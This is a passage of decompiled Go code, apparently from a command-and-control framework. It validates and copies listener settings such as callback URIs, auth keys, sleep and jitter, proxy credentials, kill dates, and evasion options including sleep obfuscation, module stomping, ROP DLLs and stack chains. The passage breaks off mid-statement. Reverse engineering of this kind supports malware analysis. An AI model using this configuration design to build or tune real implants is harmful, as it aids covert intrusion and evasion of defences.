      {
        v207 = *(__int64 **)(v206 + 8);
        v208 = *v207;
        v209 = v207[1];
      }
      else
      {
        v209 = 0;
        v208 = 0;
      }
      if ( *(RTYPE **)v206 != &RTYPE_string )
      {
        v1002 = 0;
        v210 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v210;
        log.Fatalf("Error: Invalid or non-existent 'host' key in listeners. Eg: \n%s", 63, &v1002, 1, 1);
        v209 = 0;
        v208 = 0;
      }
      v906 = v209;
      v978 = v208;
      v211 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "port", 4);
      if ( *(RTYPE **)v211 == &RTYPE_string )
      {
        v212 = *(__int64 **)(v211 + 8);
        v213 = *v212;
        v214 = v212[1];
      }
      else
      {
        v214 = 0;
        v213 = 0;
      }
      if ( *(RTYPE **)v211 != &RTYPE_string )
      {
        v1002 = 0;
        v215 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v215;
        log.Fatalf("Error: Invalid or non-existent 'port' key in listeners. Eg: \n%s", 63, &v1002, 1, 1);
        v214 = 0;
        v213 = 0;
      }
      v893 = v214;
      v961 = v213;
      v216 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "os_type", 7);
      if ( *(RTYPE **)v216 == &RTYPE_string )
      {
        v217 = *(__int64 **)(v216 + 8);
        v218 = *v217;
        v219 = v217[1];
      }
      else
      {
        v219 = 0;
        v218 = 0;
      }
      if ( *(RTYPE **)v216 != &RTYPE_string )
      {
        v1002 = 0;
        v220 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v220;
        log.Fatalf("Error: Invalid or non-existent 'os_type' key in listeners. Eg: \n%s", 66, &v1002, 1, 1);
        v219 = 0;
        v218 = 0;
      }
      v962 = v218;
      v894 = v219;
      v221 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, &unk_84C0FF, 3);
      v222 = *(_QWORD *)v221 == (_QWORD)&RTYPE_bool;
      if ( *(RTYPE **)v221 == &RTYPE_bool )
        v223 = **(_BYTE **)(v221 + 8);
      else
        v223 = 0;
      v929 = *(RTYPE **)v221;
      v858 = v223;
      if ( !v222 )
      {
        v1002 = 0;
        v224 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v224;
        log.Fatalf("Error: Invalid or non-existent 'ssl' key in listeners. Eg: \n%s", 62, &v1002, 1, 1);
      }
      v225 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "die_offline", 11);
      v226 = (v929 == &RTYPE_bool) & v858;
      v227 = *(_QWORD *)v225 == (_QWORD)&RTYPE_bool;
      if ( *(RTYPE **)v225 == &RTYPE_bool )
        v228 = **(_BYTE **)(v225 + 8);
      else
        v228 = 0;
      v929 = *(RTYPE **)v225;
      v862 = v228;
      v859 = v226;
      if ( !v227 )
      {
        v1002 = 0;
        v229 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v229;
        log.Fatalf("Error: Invalid or non-existent 'die_offline' key in listeners. Eg: \n%s", 70, &v1002, 1, 1);
      }
      v230 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "is_random", 9);
      v231 = (v929 == &RTYPE_bool) & v862;
      v232 = *(_QWORD *)v230 == (_QWORD)&RTYPE_bool;
      if ( *(RTYPE **)v230 == &RTYPE_bool )
        v233 = **(_BYTE **)(v230 + 8);
      else
        v233 = 0;
      v929 = *(RTYPE **)v230;
      v860 = v233;
      v863 = v231;
      if ( !v232 )
      {
        v1002 = 0;
        v234 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v234;
        log.Fatalf("Error: Invalid or non-existent 'is_random' key in listeners. Eg: \n%s", 68, &v1002, 1, 1);
      }
      v235 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "auth_type", 9);
      v236 = (v929 == &RTYPE_bool) & v860;
      v237 = *(_QWORD *)v235 == (_QWORD)&RTYPE_bool;
      if ( *(RTYPE **)v235 == &RTYPE_bool )
        v238 = **(_BYTE **)(v235 + 8);
      else
        v238 = 0;
      v929 = *(RTYPE **)v235;
      v864 = v238;
      v861 = v236;
      if ( !v237 )
      {
        v1002 = 0;
        v239 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v239;
        log.Fatalf("Error: Invalid or non-existent 'auth_type' key in listeners. Eg: \n%s", 68, &v1002, 1, 1);
      }
      v240 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "auth_count", 10);
      if ( *(RTYPE **)v240 == &RTYPE_float64 )
        v241 = **(double **)(v240 + 8);
      else
        v241 = 0.0;
      v865 = (v929 == &RTYPE_bool) & v864;
      if ( *(RTYPE **)v240 == &RTYPE_float64 )
      {
        v242 = (__int64)v241;
      }
      else
      {
        v1002 = 0;
        v243 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v243;
        log.Fatalf("Error: Invalid or non-existent 'auth_count' key in listeners. Eg: \n%s", 69, &v1002, 1, 1);
        v242 = 0;
      }
      v926 = v242;
      v244 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "sleep", 5);
      if ( *(RTYPE **)v244 == &RTYPE_float64 )
        v245 = **(double **)(v244 + 8);
      else
        v245 = 0.0;
      if ( *(RTYPE **)v244 == &RTYPE_float64 )
      {
        v246 = (__int64)v245;
      }
      else
      {
        if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "sleep", 5)._1 != 0 )
        {
          v1002 = 0;
          v247 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v247;
          log.Fatalf("Error: Invalid 'sleep' key in listeners. Eg: \n%s", 48, &v1002, 1, 1);
        }
        v246 = 0;
      }
      v910 = v246;
      v248 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "delay_exec", 10);
      if ( *(RTYPE **)v248 == &RTYPE_float64 )
        v249 = **(double **)(v248 + 8);
      else
        v249 = 0.0;
      if ( *(RTYPE **)v248 == &RTYPE_float64 )
      {
        v250 = (__int64)v249;
      }
      else
      {
        if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "delay_exec", 10)._1 != 0 )
        {
          v1002 = 0;
          v251 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v251;
          log.Fatalf("Error: Invalid 'delay_exec' key in listeners. Eg: \n%s", 53, &v1002, 1, 1);
        }
        v250 = 0;
      }
      v913 = v250;
      v252 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "dns_interval", 12);
      if ( *(RTYPE **)v252 == &RTYPE_float64 )
        v253 = **(double **)(v252 + 8);
      else
        v253 = 0.0;
      if ( *(RTYPE **)v252 == &RTYPE_float64 )
      {
        v254 = (__int64)v253;
      }
      else
      {
        if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "dns_interval", 12)._1 != 0 )
        {
          v1002 = 0;
          v255 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v255;
          log.Fatalf("Error: Invalid 'dns_interval' key in listeners. Eg: \n%s", 55, &v1002, 1, 1);
        }
        v254 = 0;
      }
      v912 = v254;
      v256 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "obfsleep", 8);
      if ( *(RTYPE **)v256 == &RTYPE_string )
      {
        v257 = *(__int64 **)(v256 + 8);
        v258 = *v257;
        v259 = v257[1];
      }
      else
      {
        v258 = 0;
        v259 = 0;
      }
      if ( *(RTYPE **)v256 != &RTYPE_string
        || (v259 != 3 || *(_WORD *)v258 != 20545 || *(_BYTE *)(v258 + 2) != 67)
        && (v259 != 9
         || (*(_QWORD *)v258 != 0x2D676E696C6F6F50LL || *(_BYTE *)(v258 + 8) != 48)
         && (*(_QWORD *)v258 != 0x2D676E696C6F6F50LL || *(_BYTE *)(v258 + 8) != 49)) )
      {
        v1002 = 0;
        v260 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v260;
        log.Fatalf("Error: Invalid or non-existent 'obfsleep' key in listeners. Eg: \n%s", 67, &v1002, 1, 1);
        v259 = 0;
        v258 = 0;
      }
      v895 = v259;
      v963 = v258;
      if ( v898 == 4 )
      {
        if ( *(_DWORD *)v970 == 1886680168 )
        {
          v263 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "data_encoding", 13);
          if ( *(RTYPE **)v263 == &RTYPE_string )
          {
            v264 = *(__int64 **)(v263 + 8);
            v265 = *v264;
            v266 = v264[1];
          }
          else
          {
            v265 = 0;
            v266 = 0;
          }
          if ( *(RTYPE **)v263 != &RTYPE_string
            || (v266 != 6
             || (*(_DWORD *)v265 != 1702060354 || *(_WORD *)(v265 + 4) != 13366)
             && (*(_DWORD *)v265 != 1702060354 || *(_WORD *)(v265 + 4) != 12851))
            && (v266 != 3 || *(_WORD *)v265 != 25928 || *(_BYTE *)(v265 + 2) != 120) )
          {
            v1002 = 0;
            v267 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
            *(_QWORD *)&v1002 = &RTYPE_string;
            *((_QWORD *)&v1002 + 1) = v267;
            log.Fatalf("Error: Invalid or non-existent 'data_encoding' key in listeners. Eg: \n%s", 72, &v1002, 1, 1);
            v266 = 0;
            v265 = 0;
          }
          v261 = v266;
          v262 = v265;
        }
        else
        {
          v261 = 0;
          v262 = 0;
        }
      }
      else
      {
        v261 = 0;
        v262 = 0;
      }
      v982 = v262;
      v914 = v261;
      v268 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "jitter", 6);
      if ( *(RTYPE **)v268 == &RTYPE_float64 )
        v269 = **(double **)(v268 + 8);
      else
        v269 = 0.0;
      if ( *(RTYPE **)v268 == &RTYPE_float64 )
      {
        v270 = (__int64)v269;
      }
      else
      {
        if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "jitter", 6)._1 != 0 )
        {
          v1002 = 0;
          v271 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v271;
          log.Fatalf("Error: Invalid 'jitter' key in listeners. Eg: \n%s", 49, &v1002, 1, 1);
        }
        v270 = 0;
      }
      v911 = v270;
      v1048 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "c2_uri", 6);
      if ( v1048._1 != 0 )
      {
        v272 = *(_QWORD *)v1048._0;
        v273 = *(_QWORD *)(v1048._0 + 8LL);
      }
      else
      {
        v1002 = 0;
        v274 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v274;
        log.Fatalf("Error: Invalid or non-existent 'c2_uri' key in listeners. Eg: \n%s", 65, &v1002, 1, 1);
        v273 = 0;
        v272 = 0;
      }
      v985 = (void *)v273;
      v917 = v272;
      v1049 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "c2_authkeys", 11);
      if ( v1049._1 != 0 )
      {
        v275 = *(_QWORD *)v1049._0;
        v276 = *(_QWORD *)(v1049._0 + 8LL);
      }
      else
      {
        v1002 = 0;
        v277 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v277;
        log.Fatalf("Error: Invalid or non-existent 'c2_authkeys' key in listeners. Eg: \n%s", 70, &v1002, 1, 1);
        v275 = 0;
        v276 = 0;
      }
      v989 = v276;
      v925 = v275;
      v1050 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "request_headers", 15);
      v922 = *(_QWORD *)v1050._0;
      v988 = *(void **)(v1050._0 + 8LL);
      v1051 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "response_headers", 16);
      v929 = (RTYPE *)(unsigned __int8)v1050._1;
      v921 = *(_QWORD *)v1051._0;
      v987 = *(void **)(v1051._0 + 8LL);
      v278 = (RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "useragent", 9);
      v279 = 0;
      if ( v929 != nullptr )
        v279 = v922;
      v280 = nullptr;
      if ( v929 != nullptr )
        v280 = v988;
      v281 = 0;
      if ( v1051._1 != 0 )
        v281 = v921;
      v282 = nullptr;
      if ( v1051._1 != 0 )
        v282 = v987;
      v283 = *v278 == &RTYPE_string;
      if ( *v278 == &RTYPE_string )
      {
        v284 = v278[1];
        Size = v284->Size_;
        PtrBytes = v284->PtrBytes;
      }
      else
      {
        PtrBytes = 0;
        Size = 0;
      }
      v987 = v282;
      v921 = v281;
      v988 = v280;
      v922 = v279;
      if ( !v283 )
      {
        v1002 = 0;
        v287 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v287;
        log.Fatalf("Error: Invalid or non-existent 'useragent' key in listeners. Eg: \n%s", 68, &v1002, 1, 1);
        PtrBytes = 0;
        Size = 0;
      }
      v916 = PtrBytes;
      v984 = Size;
      v288 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "proxy", 5);
      if ( *(RTYPE **)v288 == &RTYPE_string )
      {
        v289 = *(__int64 **)(v288 + 8);
        v290 = *v289;
        v291 = v289[1];
      }
      else
      {
        v291 = 0;
        v290 = 0;
      }
      v905 = v291;
      v977 = v290;
      v292 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "proxy_user", 10);
      if ( *(RTYPE **)v292 == &RTYPE_string )
      {
        v293 = *(__int64 **)(v292 + 8);
        v294 = *v293;
        v295 = v293[1];
      }
      else
      {
        v295 = 0;
        v294 = 0;
      }
      v975 = v294;
      v903 = v295;
      v296 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "proxy_pass", 10);
      if ( *(RTYPE **)v296 == &RTYPE_string )
      {
        v297 = *(__int64 **)(v296 + 8);
        v298 = *v297;
        v299 = v297[1];
      }
      else
      {
        v299 = 0;
        v298 = 0;
      }
      v976 = v298;
      v904 = v299;
      v300 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "stomp", 5);
      if ( *(RTYPE **)v300 == &RTYPE_string )
      {
        v301 = *(__int64 **)(v300 + 8);
        v302 = *v301;
        v303 = v301[1];
      }
      else
      {
        v303 = 0;
        v302 = 0;
      }
      v889 = v303;
      v955 = v302;
      v304 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "exec_method", 11);
      if ( *(RTYPE **)v304 == &RTYPE_string )
      {
        v305 = *(__int64 **)(v304 + 8);
        v306 = *v305;
        v307 = v305[1];
      }
      else
      {
        v307 = 0;
        v306 = 0;
      }
      v878 = v307;
      v944 = v306;
      v308 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "entrypoint", 10);
      if ( *(RTYPE **)v308 == &RTYPE_string )
      {
        v309 = *(__int64 **)(v308 + 8);
        v310 = *v309;
        v311 = v309[1];
      }
      else
      {
        v311 = 0;
        v310 = 0;
      }
      v880 = v311;
      v946 = v310;
      v312 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "entrypoint_offset", 17);
      if ( *(RTYPE **)v312 == &RTYPE_string )
      {
        v313 = *(__int64 **)(v312 + 8);
        v314 = *v313;
        v315 = v313[1];
      }
      else
      {
        v315 = 0;
        v314 = 0;
      }
      v945 = v314;
      v879 = v315;
      v316 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "rop_dll", 7);
      if ( *(RTYPE **)v316 == &RTYPE_string )
      {
        v317 = *(__int64 **)(v316 + 8);
        v318 = *v317;
        v319 = v317[1];
      }
      else
      {
        v319 = 0;
        v318 = 0;
      }
      v892 = v319;
      v958 = v318;
      v320 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "stack_chain", 11);
      if ( *(RTYPE **)v320 == &RTYPE_string )
      {
        v321 = *(__int64 **)(v320 + 8);
        v322 = *v321;
        v323 = v321[1];
      }
      else
      {
        v323 = 0;
        v322 = 0;
      }
      v956 = v322;
      v890 = v323;
      v324 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "fallback", 8);
      if ( *(RTYPE **)v324 == &RTYPE_string )
      {
        v325 = *(__int64 **)(v324 + 8);
        v326 = *v325;
        v327 = v325[1];
      }
      else
      {
        v327 = 0;
        v326 = 0;
      }
      if ( *(RTYPE **)v324 == &RTYPE_string )
      {
        v908 = v327;
        v979 = v326;
        if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v326, v327)._1 != 0 )
        {
          v331 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "fallback_counter", 16);
          if ( *(RTYPE **)v331 == &RTYPE_float64 )
            v329 = (__int64)**(double **)(v331 + 8);
          else
            v329 = 0;
          v328 = v908;
          v330 = v979;
        }
        else
        {
          v1003 = 0;
          v1004 = 0;
          v332 = runtime.convTstring(v979, v908);
          *(_QWORD *)&v1003 = &RTYPE_string;
          *((_QWORD *)&v1003 + 1) = v332;
          v333 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
          *(_QWORD *)&v1004 = &RTYPE_string;
          *((_QWORD *)&v1004 + 1) = v333;
          log.Fatalf(
            "Error: fallback profile '%s' is invalid. This profile does not exist in 'payload_config'. Eg: \n%s",
            97,
            &v1003,
            2,
            2);
          v328 = 0;
          v330 = 0;
          v329 = 0;
        }
      }
      else
      {
        v328 = 0;
        v329 = 0;
        v330 = 0;
      }
      v908 = v328;
      v979 = v330;
      v907 = v329;
      v334 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "killdate", 8);
      if ( *(RTYPE **)v334 == &RTYPE_string )
      {
        v335 = *(__int64 **)(v334 + 8);
        v336 = *v335;
        v337 = v335[1];
      }
      else
      {
        v337 = 0;
        v336 = 0;
      }
      v899 = v337;
      v971 = v336;
      v338 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "key_strategy_type", 17);
      if ( *(RTYPE **)v338 == &RTYPE_string )
      {
        v339 = *(__int64 **)(v338 + 8);
        v340 = *v339;
        v341 = v339[1];
      }
      else
      {
        v341 = 0;
        v340 = 0;
      }
      v901 = v341;
      v973 = v340;
      v342 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "key_strategy_value", 18);
      if ( *(RTYPE **)v342 == &RTYPE_string )
      {
        v343 = *(__int64 **)(v342 + 8);
        v344 = *v343;
        v345 = v343[1];
      }
      else
      {
        v345 = 0;
        v344 = 0;
      }
      v900 = v345;
      v972 = v344;
      v346 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "mutate_data_method", 18);
      if ( *(RTYPE **)v346 == &RTYPE_string )
      {
        v347 = *(__int64 **)(v346 + 8);
        v348 = *v347;
        v349 = v347[1];
      }
      else
      {
        v348 = 0;
        v349 = 0;
      }
      if ( *(RTYPE **)v346 == &RTYPE_string )
      {
        v896 = v349;
        v966 = v348;
        if ( v349 != 4 || *(_DWORD *)v348 != 1179012931 )
        {
          if ( v349 != 6 )
          {
            v353 = 0;
            v354 = 0;
            v352 = 0;
            v355 = 0;
            goto LABEL_530;
          }
          if ( *(_DWORD *)v348 != 1853124420 )
          {
            v353 = 0;
            v354 = 0;
            v352 = 0;
            v355 = 0;
            goto LABEL_530;
          }
          if ( *(_WORD *)(v348 + 4) != 29797 )
          {
            v353 = 0;
            v354 = 0;
            v352 = 0;
            v355 = 0;
            goto LABEL_530;
          }
        }
        v350 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "mutate_data_file", 16);
        if ( *(RTYPE **)v350 == &RTYPE_string )
        {
          v351 = *(__int64 **)(v350 + 8);
          v352 = *v351;
          v353 = v351[1];
          v354 = v896;
          v355 = v966;
        }
        else
        {
          v353 = 0;
          v354 = 0;
          v352 = 0;
          v355 = 0;
        }
      }
      else
      {
        v354 = 0;
        v353 = 0;
        v355 = 0;
        v352 = 0;
      }
LABEL_530:
      v966 = v355;
      v896 = v354;
      v967 = v352;
      v897 = v353;
      v1000 = (char *)main.interface2slice(v917, (__int64)v985);
      v918 = v356;
      v919 = v357;
      v996 = main.interface2slice(v925, v989);
      v923 = v358;
      v924 = v359;
      v1052 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "rotational_host", 15);
      if ( v1052._1 != 0 )
      {
        if ( *(RTYPE **)v1052._0 != &RTYPE_string )
          runtime.panicdottypeE(*(_QWORD *)v1052._0, &RTYPE_string, &`RTYPE_interface {}`);
        v360 = *(__int64 **)(v1052._0 + 8LL);
        v361 = *v360;
        v362 = v360[1];
        v363 = v898 == 4;
      }
      else
      {
        v1002 = 0;
        v364 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v364;
        log.Fatalf("Error: Invalid or non-existent 'rotational_host' key in listeners. Eg: \n%s", 74, &v1002, 1, 1);
        v363 = v898 == 4;
        v362 = 0;
        v361 = 0;
      }
      v920 = v362;
      v986 = v361;
      if ( v363 && *(_DWORD *)v970 == 1886680168 )
      {
        v969 = runtime.makemap(&`RTYPE_map[string]interface {}`, 17, 0);
        v998 = runtime.convTstring(v978, v906);
        v365 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "host", 4);
        *v365 = &RTYPE_string;
        v995 = (char *)&unk_B2D6C0 + 8 * v859;
        v994 = (char *)&unk_B2D6C0 + 8 * v861;
        v993 = (char *)&unk_B2D6C0 + 8 * v865;
        v992 = (char *)&unk_B2D6C0 + 8 * v863;
        if ( dword_B89DB0 != 0 )
        {
          v367 = runtime.gcWriteBarrier2();
          v366 = v998;
          *v367 = (void *)v998;
          v367[1] = (void *)v365[1];
        }
        else
        {
          v366 = v998;
        }
        v365[1] = v366;
        v998 = runtime.convTstring(v961, v893);
        v368 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "port", 4);
        *v368 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v370 = runtime.gcWriteBarrier2();
          v369 = v998;
          *v370 = (void *)v998;
          v370[1] = (void *)v368[1];
        }
        else
        {
          v369 = v998;
        }
        v368[1] = v369;
        v998 = runtime.convTstring(v962, v894);
        v371 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "os_type", 7);
        *v371 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v373 = runtime.gcWriteBarrier2();
          v372 = v998;
          *v373 = (void *)v998;
          v373[1] = (void *)v371[1];
        }
        else
        {
          v372 = v998;
        }
        v371[1] = v372;
        v374 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, &unk_84C0FF, 3);
        *v374 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v375 = (void *)v374[1];
          *runtime.gcWriteBarrier1() = v375;
        }
        v374[1] = v995;
        v998 = runtime.convTslice(v1000, v918, v919);
        v376 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "c2_uri", 6);
        *v376 = &`RTYPE_[]string`;
        if ( dword_B89DB0 != 0 )
        {
          v378 = runtime.gcWriteBarrier2();
          v377 = v998;
          *v378 = (void *)v998;
          v378[1] = (void *)v376[1];
        }
        else
        {
          v377 = v998;
        }
        v376[1] = v377;
        v998 = runtime.convTslice(v996, v923, v924);
        v379 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "c2_authkeys", 11);
        *v379 = &`RTYPE_[]string`;
        if ( dword_B89DB0 != 0 )
        {
          v381 = runtime.gcWriteBarrier2();
          v380 = v998;
          *v381 = (void *)v998;
          v381[1] = (void *)v379[1];
        }
        else
        {
          v380 = v998;
        }
        v379[1] = v380;
        v382 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "is_random", 9);
        *v382 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v383 = (void *)v382[1];
          *runtime.gcWriteBarrier1() = v383;
        }
        v382[1] = v994;
        v998 = runtime.convT64(v926);
        v384 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "auth_count", 10);
        *v384 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v386 = runtime.gcWriteBarrier2();
          v385 = v998;
          *v386 = (void *)v998;
          v386[1] = (void *)v384[1];
        }
        else
        {
          v385 = v998;
        }
        v384[1] = v385;
        v387 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "auth_type", 9);
        *v387 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v388 = (void *)v387[1];
          *runtime.gcWriteBarrier1() = v388;
        }
        v387[1] = v993;
        v998 = runtime.convTstring(v986, v920);
        v389 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "rotational_host", 15);
        *v389 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v391 = runtime.gcWriteBarrier2();
          v390 = v998;
          *v391 = (void *)v998;
          v391[1] = (void *)v389[1];
        }
        else
        {
          v390 = v998;
        }
        v389[1] = v390;
        v998 = runtime.convTstring(v984, v916);
        v392 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "useragent", 9);
        *v392 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v394 = runtime.gcWriteBarrier2();
          v393 = v998;
          *v394 = (void *)v998;
          v394[1] = (void *)v392[1];
        }
        else
        {
          v393 = v998;
        }
        v392[1] = v393;
        v395 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "die_offline", 11);
        *v395 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v396 = (void *)v395[1];
          *runtime.gcWriteBarrier1() = v396;
        }
        v395[1] = v992;
        v998 = runtime.convT64(v910);
        v397 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "sleep", 5);
        *v397 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v399 = runtime.gcWriteBarrier2();
          v398 = v998;
          *v399 = (void *)v998;
          v399[1] = (void *)v397[1];
        }
        else
        {
          v398 = v998;
        }
        v397[1] = v398;
        v998 = runtime.convT64(v913);
        v400 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "delay_exec", 10);
        *v400 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v402 = runtime.gcWriteBarrier2();
          v401 = v998;
          *v402 = (void *)v998;
          v402[1] = (void *)v400[1];
        }
        else
        {
          v401 = v998;
        }
        v400[1] = v401;
        v998 = runtime.convT64(v911);
        v403 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "jitter", 6);
        *v403 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v405 = runtime.gcWriteBarrier2();
          v404 = v998;
          *v405 = (void *)v998;
          v405[1] = (void *)v403[1];
        }
        else
        {
          v404 = v998;
        }
        v403[1] = v404;
        v998 = runtime.convTstring(v963, v895);
        v406 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "obfsleep", 8);
        *v406 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v408 = runtime.gcWriteBarrier2();
          v407 = v998;
          *v408 = (void *)v998;
          v408[1] = (void *)v406[1];
        }
        else
        {
          v407 = v998;
        }
        v406[1] = v407;
        v998 = runtime.convTstring(v982, v914);
        v409 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "data_encoding", 13);
        *v409 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v411 = runtime.gcWriteBarrier2();
          v410 = v998;
          *v411 = (void *)v998;
          v411[1] = (void *)v409[1];
        }
        else
        {
          v410 = v998;
        }
        v409[1] = v410;
        if ( v922 != 0 )
        {
          v412 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "request_headers", 15);
          *v412 = v922;
          if ( dword_B89DB0 != 0 )
          {
            v414 = runtime.gcWriteBarrier2();
            v413 = v988;
            *v414 = v988;
            v414[1] = (void *)v412[1];
          }
          else
          {
            v413 = v988;
          }
          v412[1] = v413;
        }
        if ( v921 != 0 )
        {
          v415 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "response_headers", 16);
          *v415 = v921;
          if ( dword_B89DB0 != 0 )
